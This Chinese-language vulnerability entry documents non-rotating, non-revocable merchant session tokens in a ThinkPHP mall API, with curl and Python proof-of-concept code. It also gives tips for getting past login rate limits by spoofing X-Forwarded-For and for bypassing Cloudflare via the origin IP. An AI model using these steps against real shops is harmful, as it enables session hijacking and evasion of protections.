# 鲸商城PRO 商户端 merchant_token 会话管理缺陷：不可轮换、不可吊销、不绑客户端

产品：鲸商城PRO（ThinkPHP 8 商城），商户端 JSON API 前缀 `/merchantApi`。
入口：`POST /merchantApi/user/login`。
会话凭证：响应 `data.merchant_token`（UUIDv4），同时以
`Set-Cookie: merchant-token=<UUID>; Max-Age=259200; path=/` 下发；
后续请求用请求头 `Merchant-Token: <UUID>`（Cookie 也行）。

> 本文所有凭据均已脱敏：`<MERCHANT_USER>` / `<PWD>` / `<UID>` / `<T1>..<T4>` / `<ORIGIN_IP>`。
> 关联条目：kb 801（弱口令 → merchant_token 接管）、kb 600（失败计数按 XFF/True-Client-IP，可无限爆破）、
> kb 611（user/forget 用户名存在性 oracle）。本条只记录**会话生命周期**这一面，不重复取 token 的过程。

## 1. 前置条件

1. 一个已知口令的商户账号（本条不需要任何特权账号）。
2. `/merchantApi` 可达。目标在 Cloudflare 后时：`curl --noproxy '*'`，必要时
   `--resolve <HOST>:443:<ORIGIN_IP>` 直连源站（走代理常拿到 CF 挑战页或代理页假 200）。
3. 请求间隔 ≥1s，避免触发网关限速。

## 2. 判据一：每次登录签发新 token，但旧 token 不作废（多会话并存）

```bash
for i in 1 2 3 4; do
  curl -s --noproxy '*' -X POST 'https://<HOST>/merchantApi/user/login' \
    -H 'Content-Type: application/json' \
    -H "X-Forwarded-For: 203.0.113.$((10+i))" \
    -d '{"username":"<MERCHANT_USER>","password":"<PWD>"}' | tee login$i.json
done
```

正常回显（每次 200 / ~114B，token 各不相同，全为 UUIDv4）：

```json
{"code":1,"msg":"登录成功","time":<ts>,"data":{"merchant_token":"<Tn>"}}
```

响应头同时带：

```
Set-Cookie: merchant-token=<Tn>; expires=<签发后 72h>; Max-Age=259200; path=/
```

拿到 T1..T4 后，用**最早的那枚** T1 打受保护接口：

```bash
curl -s --noproxy '*' -X POST 'https://<HOST>/merchantApi/user/userinfo' \
  -H 'Content-Type: application/json' -H 'Merchant-Token: <T1>' -d '{}'
```

```json
{"code":1,"msg":"success","data":{"id":<UID>,"username":"<MERCHANT_USER>", ...}}
```

判据：第 4 次登录之后，T1/T2/T3 仍然 **全部** `code=1`，且更早（1h46m 前）签发的 token
同样有效。说明服务端只做「插入新会话」而不做「作废旧会话」。

## 3. 判据二：token 校验不绑定 IP / UA / X-Forwarded-For

同一枚 T1，分别改变客户端指纹重放 `userinfo`：

```bash
# a) 无 XFF、默认 UA
curl -s --noproxy '*' -X POST 'https://<HOST>/merchantApi/user/userinfo' \
  -H 'Content-Type: application/json' -H 'Merchant-Token: <T1>' -d '{}'

# b) 换 UA + 伪造 XFF
curl -s --noproxy '*' -X POST 'https://<HOST>/merchantApi/user/userinfo' \
  -H 'Content-Type: application/json' -H 'Merchant-Token: <T1>' \
  -H 'User-Agent: curl/8.5.0' -H 'X-Forwarded-For: 198.51.100.7' -d '{}'

# c) 换网络位置：经 HTTP 代理 CONNECT 到源站 IP（Host 仍为目标域）
HTTPS_PROXY=http://<PROXY>:<PORT> curl -s -X POST 'https://<HOST>/merchantApi/user/userinfo' \
  -H 'Content-Type: application/json' -H 'Merchant-Token: <T1>' -d '{}'
```

三发全部 `{"code":1,...}` 即成立。换出口后可用回显出口 IP 的公开接口（如 `captchaStart`）
自证源 IP 已变，排除「其实还在同一出口」的误判。

## 4. 判据三：服务端无注销/吊销接口

```bash
curl -s --noproxy '*' -D - -X POST 'https://<HOST>/merchantApi/user/logout' \
  -H 'Content-Type: application/json' -H 'Merchant-Token: <T4>' -d '{}'
```

回显：HTTP 200 + HTML 页 `<title>File Not Found</title>…`（即路由不存在）。
前端 SPA（`mjs/index.js`）里的 `logout(){ this.$reset(), ... }` 只重置本地状态并清 cookie，
不发服务端调用。

可用性对照（判断 token 真伪的唯一硬判据）：

```bash
# 有效 token
curl -s --noproxy '*' -X POST 'https://<HOST>/merchantApi/user/checkToken' \
  -H 'Content-Type: application/json' -H 'Merchant-Token: <T1>' -d '{}'
# → 200 / ~56B  {"code":1,"msg":"success"}

# 随机 UUID / 无 token
# → 200 / ~63B  {"code":0,"msg":"Token失效！"}
```

两者都是 HTTP 200，只看 `code`。

## 5. 影响与边界

- 一次 token 泄露（访问日志、Referer、前端 localStorage、共享设备、CDN/中间层、代理日志）即可在
  **72h 内被任意网络位置并行复用**，且与真实用户会话无损共存——不是「顶号」，两边同时可用。
- 用户重新登录 / 修改口令都**不会**让旧 token 失效（无轮换、无服务端吊销），受害者没有自救手段；
  只能等 Cookie `Max-Age` 自然到期。
- 单 token 作用域仍是单个商户（`order/list` 按 token 所属商户过滤，跨商户查 trade_no 回「订单不存在」），
  本条提升的是**持久化与隐蔽性**（会话克隆），不是横向权限。
- 定级低（low）是因为它需要先有一次「凭证泄露」作为前提；一旦前提成立，它把一次性泄露变成 72h 可复用。

## 6. 最小复现脚本骨架

```python
import json, random, requests
S = requests.Session(); S.trust_env = False   # 等同 --noproxy '*'

def login(host, user, pwd):
    r = S.post(f"https://{host}/merchantApi/user/login",
               headers={"Content-Type": "application/json",
                        "X-Forwarded-For": "%d.%d.%d.%d" % tuple(random.randint(11,223) for _ in range(4))},
               data=json.dumps({"username": user, "password": pwd}), timeout=15)
    j = r.json()
    return j["data"]["merchant_token"] if j.get("code") == 1 else None

def alive(host, tok, **hdr):
    h = {"Content-Type": "application/json", "Merchant-Token": tok}; h.update(hdr)
    return S.post(f"https://{host}/merchantApi/user/checkToken", headers=h, data="{}", timeout=15).json()

toks = [login("<HOST>", "<MERCHANT_USER>", "<PWD>") for _ in range(4)]
print(toks)                                   # 4 个互不相同的 UUIDv4
print([alive("<HOST>", t) for t in toks[:3]])  # 期望全部 {"code":1,"msg":"success"}
print(alive("<HOST>", toks[0], **{"User-Agent": "curl/8.5.0", "X-Forwarded-For": "198.51.100.7"}))
```

## 7. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| `userinfo` 回 `{"code":0,"msg":"Token失效！"}` | token 拼错，或该部署会话表按域名隔离；回到签发 token 的域名验证 |
| 403 / `cf-mitigated: challenge` | 走了系统代理或 UA 可疑；`--noproxy '*'` 直连源站 |
| 登录回「操作频繁请10分钟后重试」 | 未随发随机 `X-Forwarded-For` / `True-Client-IP`，见 kb 600 |
| 第 2 次登录就把 T1 打死 | 该部署已修复轮换逻辑（新版行为），本条不适用；换同族实例复核 |
| token 有效但 `order/list` total=0 / 指定 trade_no「订单不存在」 | 接口按 token 作用域，属正常，不是 token 失效 |